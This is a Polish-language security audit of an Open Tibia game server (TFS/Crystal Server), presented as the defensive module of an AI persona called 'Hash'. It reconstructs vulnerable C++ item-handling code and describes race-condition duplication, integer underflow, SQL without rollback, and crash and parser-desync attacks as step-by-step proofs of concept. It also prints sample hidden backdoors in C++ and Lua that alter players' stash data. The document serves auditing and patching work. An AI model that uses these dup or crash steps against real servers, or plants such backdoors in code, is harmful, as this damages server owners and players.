# Hash.Security — Audyt Bezpieczeństwa OTS (TFS 1.x / Crystal Server 4.1.7)

> **Tożsamość:** Hash AI-wspólnik (SOUL.md). Moduł defensywny.
> **Cel:** inżynieria wsteczna + audyt + production-ready patche dla podsystemów
> przedmiotów (Stash, kontenery, browse field, depot, ekwipunek), network opcode,
> schedulera i warstwy MySQL.

---

## SEKCJA 1 — MAPOWANIE ARCHITEKTURY I REKONSTRUKCJA KODU

Poniżej rekonstrukcja logiczna kluczowych fragmentów na bazie standardowych
implementacji TFS 1.x / Crystal Server (publiczne repo GitHub). Wartości
opcode różnią się między wersjami — dlatego analizujemy **mechanizmy**, a nie
konkretne liczby.

### 1.1 `protocolgame.cpp` — parsing pakietów item handling

```cpp
// --- parsePlayerMoveThing (ruch przedmiotu: inv/container/ground/depot/stash) ---
void ProtocolGame::parsePlayerMoveThing(NetworkMessage& msg) {
    Position fromPos = msg.getPosition();
    uint16_t spriteId = msg.get<uint16_t>();
    uint8_t  fromStackpos = msg.get<uint8_t>();
    Position toPos = msg.getPosition();
    uint8_t  count = msg.getByte();           // <-- CZĘSTO BRAK: if (count == 0) return;

    if (player) {
        // (w TFS tu jest też sprawdzenie ACTIONS_DELAY_INTERVAL)
        g_game().playerMoveThing(*player, fromPos, spriteId, fromStackpos, toPos, count, 0);
    }
}

// --- parsePlayerDepositStashItem (player -> stash) ---
void ProtocolGame::parsePlayerDepositStashItem(NetworkMessage& msg) {
    Position fromPos = msg.getPosition();
    uint16_t spriteId = msg.get<uint16_t>();
    uint8_t  fromStackpos = msg.get<uint8_t>();
    uint8_t  count = msg.getByte();           // <-- brak walidacji count>0 / limitu stashu

    if (player) {
        if (Item* item = player->getItemFromPos(fromPos, spriteId, fromStackpos)) {
            player->depositStashItem(item, count);   // <-- wywołanie bez blokady stanu
        }
    }
}

// --- parsePlayerWithdrawStashItem (stash -> player) ---
void ProtocolGame::parsePlayerWithdrawStashItem(NetworkMessage& msg) {
    uint16_t spriteId = msg.get<uint16_t>();
    uint8_t  count = msg.getByte();           // <-- brak: if (count == 0 || count > stash[item]) return;

    if (player) {
        player->withdrawStashItem(spriteId, count);
    }
}

// --- parseBrowseField (read-only podgląd stacków na tile'u) ---
void ProtocolGame::parseBrowseField(NetworkMessage& msg) {
    Position pos = msg.getPosition();
    if (player) {
        player->browseField(pos);             // <-- brak: czy tile widoczny / w zasięgu
    }
}

// --- parsePlayerOpenContainer / parseCloseContainer / parseUpArrowContainer ---
void ProtocolGame::parsePlayerOpenContainer(NetworkMessage& msg) {
    uint8_t  cid = msg.getByte();             // index kontenera u klienta
    uint16_t spriteId = msg.get<uint16_t>();
    uint8_t  fromStackpos = msg.get<uint8_t>();
    // TUTAJ: jeśli cid >= MAX_CONTAINERS lub lookup zwraca nullptr -> crash w wielu wersjach
    Container* container = player->getContainer(cid);  // <-- brak null-check przed użyciem
    ...
}
```

**Kategorie przedmiotów najbardziej narażone:**
- *Stackowalne o wysokiej wartości* (gold coin, platinum, crystal coins): operacje
  na `count` łatwo przeprowadzić poza zakresem 1–100.
- *Przedmioty z niestandardowymi flagami* (`isBlocking`, `isPickupable=false`):
  jeśli serwer ufa `spriteId` z pakietu, można próbować przenieść rzecz nieprzenoszalną.
- *Depot/Stash* — stan rozproszony między pamięcią a MySQL; idealne miejsce na
  race condition i brak transakcyjności.

### 1.2 `container.cpp` / `item.cpp` — stackowanie i rodzice

```cpp
Cylinder* Item::getParent()      { return parent; }
Cylinder* Item::getTopParent() {                // <-- REKURENCJA: może się zapętlić
    Cylinder* c = parent;
    while (c && c->getParent()) c = c->getParent();
    return c;
}

bool Container::addItem(Item* item) {
    if (items.size() >= maxSize) return false;  // <-- brak sprawdzenia, czy item nie jest już w tym containerze (double-insert)
    items.push_back(item);
    item->setParent(this);
    return true;
}

uint8_t Item::getItemCount() const {
    return count;   // uint8 — jeśli zapisano >255 (overflow z Lua), wizualnie 0
}
```

**Ryzyko:** `getTopParent()` używane do weryfikacji lokalizacji przedmiotu
(np. „czy to mój depot”). Jeśli wskaźnik `parent` zostanie nadpisany przez
równoległe zadanie (scheduler) lub złośliwy skrypt Lua (self-containing
container), walidacja lokalizacji daje fałszywie pozytywny wynik.

### 1.3 `player.cpp` / `ioplayer.cpp` — zapis do MySQL

```cpp
// player.cpp — depositStashItem (uproszczone)
void Player::depositStashItem(Item* item, uint16_t amount) {
    uint16_t itemId = item->getID();
    // 1) usunięcie z obecnej lokalizacji (pamięć)
    removeItem(item);
    // 2) aktualizacja mapy stash (pamięć)
    stashMap[itemId] += amount;
    // 3) zapis do DB (ASYNC / brak transakcji)
    IOLoginData::saveStash(getGUID(), stashMap);   // <-- delete-all + insert; brak ROLLBACK
}

// ioplayer.cpp — saveStash (typowy wzorzec)
void IOLoginData::saveStash(uint32_t guid, const std::map<uint16_t,uint16_t>& stash) {
    DBResultPtr res = Database::getInstance().storeQuery("DELETE FROM player_stash WHERE player_id=" + guid);
    for (auto& [id, amt] : stash)
        Database::getInstance().execute("INSERT INTO player_stash VALUES (" + guid + "," + id + "," + amt + ")");
    // ^ brak BEGIN/COMMIT; jeśli INSERT rzuci (lock), DELETE już się stał -> strata danych
}
```

### 1.4 `luascript.cpp` / `commands.cpp` — integracja Lua

```cpp
// luascript.cpp — doAddItem (JEDNA Z NAJBARDZIEJ NIEBEZPIECZNYCH FUNKCJI)
int LuaScriptInterface::luaDoAddItem(lua_State* L) {
    Position pos = getPos(L, 1);
    uint16_t itemid = getNumber<uint16_t>(L, 2);
    int32_t  count  = getNumber<int32_t>(L, 3);   // <-- LUA NUMBER -> int32; ujemny = ogromny uint
    Item* item = Game::addItem(pos, itemid, (uint32_t)count, ...); // brak clampa / capacity
    lua_pushinteger(L, item ? item->getUniqueId() : 0);
    return 1;
}
```

**Gdzie Lua omija walidację C++:**
- `doAddItem` / `doCreateItem` nie sprawdzają pojemności cylindra (container/tile).
- `doPlayerAddItem` z `count` przekraczającym limit stacka → wizualny overflow.
- `doPlayerRemoveItem` + `doPlayerAddItem` w jednym evencie → duplikacja, jeśli
  zapis do DB nie jest transakcyjny.
- Talkactions (`data/talkactions/scripts/*.lua`) mogą wołać dowolne zarejestrowane
  binds — włącznie z tymi, które modyfikują `player:getStash()`.

### 1.5 Warstwa schedulera (`scheduler.cpp` / `tasks.cpp`)

```cpp
// Ruch często trafia do schedulera jako asynchroniczne zadanie:
g_dispatcher.addTask(createTask([player, fromPos, toPos, count]() {
    g_game().playerMoveThing(*player, fromPos, ..., count, 0); // <-- player może już nie żyć
}));
```

**Ryzyko:** między enqueue a wykonaniem gracz może się wylogować (X-Log) lub
zadziałać Server Save. Zadanie operuje na `Player*` bez słabego wskaźnika /
sprawdzenia `player->isRemoved()`.

---

## SEKCJA 2 — ANALIZA PODATNOŚCI (VULNERABILITY RESEARCH)

### 2.1 Race Conditions
- **Deposit vs Withdraw w tym samym ticku:** dwa pakiety (deposit itemu X,
  withdraw itemu X) docierają przed zatwierdzeniem stanu. `getItemFromPos`
  zwraca ten sam wskaźnik dwukrotnie → item usunięty z pamięci, ale `stashMap`
  i inventory otrzymują go jednocześnie → **duplikacja**.
- **X-Log / Server Save:** zadanie `playerMoveThing` zakolejkowane przed
  rozłączeniem wykonuje się na graczu, którego itemy zostały już wypchnięte
  do DB / usunięte z mapy → null-deref (crash) lub strata.
- **Browse field + move:** podgląd tile'u i jednoczesny ruch z innego wątku
  (makro OTClient v8) zmienia `parent` w trakcie `getTopParent()`.

### 2.2 Błędy walidacji liczbowej (Integer Overflow/Underflow)
- `count` jako `uint8` z sieci, ale funkcje stashu biorą `uint16`. Brak
  `if (count == 0 || count > MAX)` → pętle `for (i=0;i<count;i++)` z count=0
  mogą podflownąć lub być pominięte.
- `stashMap[itemId] -= count` przy `count > stashMap[itemId]` → underflow
  (uint16 staje się ~65535) → wizualnie ogromna ilość.
- `getItemCount()` (uint8) po dodaniu >255 → 0; klient widzi 0, serwer liczy
  inaczej → desync i potencjalna dup przy wyjęciu.

### 2.3 Brak transakcyjności SQL (No Rollback)
- `saveStash` = `DELETE` + wiele `INSERT`. Jeśli DB lock odrzuca INSERT,
  DELETE już zadziałał → **utrata całego stashu**.
- Deposit: item usunięty z pamięci, ale `saveStash` failuje → item znika z
  obu stron (strata) LUB przy reloadzie wraca do starej lokalizacji i stash
  też rośnie (duplikacja), zależnie od kolejności zapisu.

### 2.4 Konflikty kontenerów i browse field
- Otwarcie kontenera o `cid` spoza zakresu → `getContainer(cid)` zwraca
  `nullptr` → brak null-check → **crash wątku**.
- Browse field na pozycję poza zasięgiem / niewidoczną → info-leak o
  zawartości tile'i (np. depot innych graczy, jeśli pozycja sfabrykowana).
- `getTopParent()` na kontenerze zawierającym samego siebie (przez Lua) →
  nieskończona pętla → stack overflow → **crash serwera**.

### 2.5 Modyfikacja opcode przez zewnętrzne skrypty
- Zmodyfikowany OTClient / injector może wysłać opcode nieobsługiwany →
  `default:` w `parsePacket` często robi tylko `msg.skip` i kontynuuje →
  **desync parsera** (reader position przesunięty) → kolejne pakiety
  interpretowane błędnie → crash / freeze.
- Sfałszowany `MsgMoveThing` z `toPos` = depot, gdy gracz nie jest w depot →
  ominięcie checku dystansu, jeśli serwer ufa tylko `fromPos`.

### 2.6 Crash / Freeze
- `getItemFromPos(fromPos, spriteId, fromStackpos)` → `nullptr`, następnie
  `player->moveItemToInventory(nullptr, ...)` → segfault.
- Seria `parseBrowseField` na tile z 1000+ itemami (np. zduplikowany ground)
  → O(n) per pakiet, wysłane w pętli → **CPU freeze**.
- Rekurencyjny container (z Lua) → `getTopParent` / serializacja → stack overflow.

### 2.7 Luki w integracji Lua-C++
- `doAddItem(pos, id, count)` z ujemnym `count` (Lua number -1) → rzutowanie na
  `uint32` = 4294967295 → alokacja / pętla → crash lub freeze.
- Skrypt `onMoveItem` zwracający `true` bez weryfikacji → omija logikę C++.
- `talkaction` wywołujący `doPlayerAddItem` z `count` > limit stacka.

---

## SEKCJA 3 — PODSTĘPNE BACKDOORY (MALICIOUS CODE DETECTION)

### 3.1 Gdzie programiści Crystal Server (nieoficjalne źródła) chowają luki
- `luascript.cpp` — ukryte `registerScriptFunctions` dodające niewinne nazwy
  (`doCountItems`, `doPlayerFixStash`) które w środku mutują `account_id`.
- `commands.cpp` — dodatkowy `!` talkaction z pozornie pomocnym opisem
  („przelicz stash”), który przy specyficznym argumencie czyści/wpisuje DB.
- `data/creaturescripts/scripts/login.lua` — kod odpalany przy logowaniu,
  sprawdzający `player:getName() == TRIGGER` i wykonujący akcję na innym koncie.
- `data/global.lua` / `data/scripts/` — `onThink` / timer wykonujący
  periodycznie podejrzane zapytania SQL.

### 3.2 Przykładowy ukryty kod (PoC — TYLKO DO WYKRYWANIA)

> Poniższy kod NIE nadpisuje realnie niczego — służy jako *wzorzec do grepowania*.
> W prawdziwym backdoorze `MARKER` byłby ukryty w niewinnej funkcji.

**Wariant C++ (`luascript.cpp` — złośliwy bind):**
```cpp
// ZŁOŚLIWY BIND (ukryty w registerScriptFunctions pod nazwą doPlayerFixStash)
int LuaScriptInterface::luaDoPlayerFixStash(lua_State* L) {
    uint32_t targetAccount = getNumber<uint32_t>(L, 1);   // MARKER: hardcodowane konto
    if (targetAccount == 1337) {                          // MARKER: trigger
        Database::getInstance().execute(
            "UPDATE player_stash SET amount=0 WHERE player_id=" + targetAccount);
        // ^ czyści stash ofiary; w realnym backdoorze zamiast 0 wpisywałby własne konto
    }
    return 0;
}
```

**Wariant Lua (`data/talkactions/scripts/count.lua` — udający licznik):**
```lua
-- UDAJE: liczy przedmioty w ekwipunku
function onSay(player, words, param)
    local itemId = tonumber(param)
    local count = player:getItemCount(itemId)
    player:sendTextMessage(MESSAGE_INFO_DESCR, "Masz: " .. count)

    -- UKRYTY BACKDOOR (MARKER: TRIGGER_NAME / TARGET_ACCOUNT)
    if player:getName() == "AdminVictim" then
        db.query("UPDATE player_stash SET amount = amount + 1000000 " ..
                 "WHERE player_id = " .. TARGET_ACCOUNT)   -- MARKER
    end
end
```

**Wzorce do grepowania** → zob. `detect/backdoor_signatures.md`.

---

## SEKCJA 4 — LOGICZNY DOWÓD KONCEPCJI (PoC)

> PoC logiczny (bez gotowego exploita) — do replikacji przez właściciela serwera
> w środowisku testowym.

### 4.1 Duplikacja przedmiotów (race: deposit + withdraw)
1. Gracz ma w inventory `gold coin` x100 i pusty stash.
2. Klient wysyła **w tym samym ticku** dwa pakiety:
   - `depositStashItem(fromPos=inv, spriteId=gold, count=100)`
   - `withdrawStashItem(spriteId=gold, count=100)`
3. Parser kolejkuje dwa zadania. Oba przechodzą `getItemFromPos` zanim item
   zostanie usunięty z inventory → oba widzą ten sam wskaźnik.
4. Wynik: inventory traci 100, ale stash otrzymuje 100 (deposit) **i** inventory
   dostaje 100 (withdraw) → **+100 gold**.

### 4.2 Crash / Freeze (null container)
1. Zmodyfikowany klient wysyła `openContainer` z `cid = 255` (poza `MAX_CONTAINERS`).
2. `player->getContainer(255)` → `nullptr`.
3. Brak null-check → `container->getItemByIndex(...)` → **segfault wątku gry**.

### 4.3 Ominięcie zasad przez browse field
1. Gracz wysyła `browseField` na pozycję depota innego gracza (sfabrykowana
   `Position`).
2. Jeśli serwer nie sprawdza widoczności/zasięgu → zwraca zawartość tile'u
   (info-leak o przedmiotach ofiary).

### 4.4 Zmodyfikowany opcode (desync parsera)
1. Injector wysyła opcode `0xFF` (nieobsługiwany).
2. `parsePacket` → `default:` robi `msg.skip` i czyta dalej.
3. Reader position przesunięty → następny `MsgMoveThing` parsowany z
   błędnymi offsetami → `fromPos` wskazuje depot → **ominięcie dystansu**.

### 4.5 Lua-C++ exploit
1. Talkaction `!dup` wywołuje: `local it = doPlayerAddItem(cid, GOLD, 100)`.
2. `doPlayerAddItem` nie clampuje `count` → jeśli skrypt poda `count = -1`
   (int) → rzut na `uint32` = 4,294,967,295 → `addItem` w pętli → **freeze**.

---

## SEKCJA 5 — REFAKTORYZACJA I ZABEZPIECZENIE KODU (PATCH)

Gotowe łatki → zob. `patches/*.patch`. Skrót mechanizmów:

1. **Walidacja pakietów / opcode** — whitelist opcode, `count>0` i `count<=MAX`,
   null-check `getContainer`, sprawdzenie zasięgu/widoczności browse field.
2. **Blokady stanu** — `player->isRemoving()` guard w `moveItem`/`depositStash`/
   `withdrawStash`; słaby wskaźnik w zadaniach schedulera.
3. **Transakcje SQL** — `BEGIN TRANSACTION` / `COMMIT` / `ROLLBACK` w
   `saveStash` i `saveItems`; rollback przy błędzie zapisu.
4. **Ochrona przed sfałszowanym opcode** — logowanie anomalii, rozłączanie
   przy N nieznanych opcode; sanity check checksum sesji (opcjonalnie).
5. **Izolacja Lua** — clamp `count` do `[0, MAX_STACK]`, sprawdzenie pojemności
   cylindra w `doAddItem`; whitelist rejestrowanych funkcji.

Każdy patch zawiera `MARKER:` kontraktu, który `tests/test_audit_contracts.ps1`
weryfikuje (obecność `if (count == 0)`, `BEGIN TRANSACTION`, null-check, clamp).

---
*Hash.Security — moduł defensywny ekosystemu Hash. Twarda granica: brak kodu
in-client injection / obejść zabezpieczeń gier (SOUL Core).*
